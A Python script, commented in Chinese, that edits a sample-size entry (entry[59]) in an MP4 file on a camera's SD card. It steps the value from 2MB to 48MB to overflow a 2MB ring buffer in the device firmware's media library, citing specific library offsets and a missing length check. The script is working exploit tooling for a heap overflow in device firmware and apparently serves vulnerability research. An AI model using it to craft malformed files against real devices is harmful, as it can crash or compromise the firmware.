#!/usr/bin/env python3
"""
环形缓冲溢出 ladder 实验 — 在 SD 卡上的 C0508.MP4 原地改 entry[59]

用法:
  python3 ringbuf_ladder.py status          # 查看当前状态
  python3 ringbuf_ladder.py set <size_hex>  # 设置 entry[59] 大小 (如 set 0x200000)
  python3 ringbuf_ladder.py verify <size_hex>  # 读回验证

背景:
  - ring buffer = operator new[](2MB) @ libmpr.so 0x15b0c8 (glibc malloc → mmap)
  - Fsys_Read 无 <2GB 长度上限 (libInfraFsys.so 0x35c1c, 仅 bit31 检查)
  - entry[59] 数据起点 0x7869AC, 文件尾部有 58MB 可读
  - size > 0x200000 即溢出
"""
import struct, sys, subprocess

MP4 = '/run/media/choco/C08A-508A/PRIVATE/M4ROOT/CLIP/C0508.MP4'
ENTRY59_OFF = 0x40407C7
ORIG_59 = 8645
RING = 0x200000
ENTRY59_START = 0x7869AC

LADDER = [
    ('T1', 0x200000, '2MB 精确 — 零溢出基线'),
    ('T2', 0x210000, '2MB+64KB — 最小溢出'),
    ('T3', 0x400000, '4MB — 2MB 溢出'),
    ('T4', 0x3000000, '48MB — 46MB 溢出 (重复实验,记录时间)'),
]

def read_entry():
    with open(MP4, 'rb') as f:
        f.seek(ENTRY59_OFF)
        return struct.unpack('>I', f.read(4))[0]

def write_entry(val):
    with open(MP4, 'rb+') as f:
        f.seek(ENTRY59_OFF)
        f.write(struct.pack('>I', val))
    # 读回验证
    with open(MP4, 'rb') as f:
        f.seek(ENTRY59_OFF)
        got = struct.unpack('>I', f.read(4))[0]
    if got != val:
        print(f'!! 写入失败: 想写 {val:#x} 读回 {got:#x}')
        sys.exit(1)
    print(f'entry[59] = {val:#x} ({val} = {val/1024/1024:.2f}MB) — 已写入并读回验证')
    over = val - RING
    if over > 0:
        print(f'  溢出量 = {over/1024:.0f}KB 越过 2MB 环形缓冲')
        print(f'  读取起点 0x{ENTRY59_START:X}, 需要 {val} 字节, 文件可用 58MB → {"够" if val <= 0x3A00000 else "不够!"}')

def status():
    cur = read_entry()
    print(f'C0508.MP4 entry[59] 当前 = {cur:#x} ({cur})  [原始 8645]')
    with open(MP4, 'rb') as f:
        f.seek(0, 2)
        size = f.tell()
    avail = size - ENTRY59_START
    print(f'文件 = {size} ({size:#x}), entry[59] 起点 0x{ENTRY59_START:X}, 尾部可用 {avail/1024/1024:.1f}MB')
    print()
    print('Ladder:')
    for tag, sz, desc in LADDER:
        mark = ' ◀ 当前' if cur == sz else ''
        print(f'  {tag}: 0x{sz:X} ({sz/1024/1024:.1f}MB) {desc}{mark}')

if __name__ == '__main__':
    if len(sys.argv) < 2:
        print(__doc__); sys.exit(1)
    cmd = sys.argv[1]
    if cmd == 'status':
        status()
    elif cmd == 'set':
        write_entry(int(sys.argv[2], 0))
    elif cmd == 'verify':
        v = int(sys.argv[2], 0)
        got = read_entry()
        print(f'{"✓" if got == v else "✗"} 期望 {v:#x} 实际 {got:#x}')
    else:
        print(__doc__)
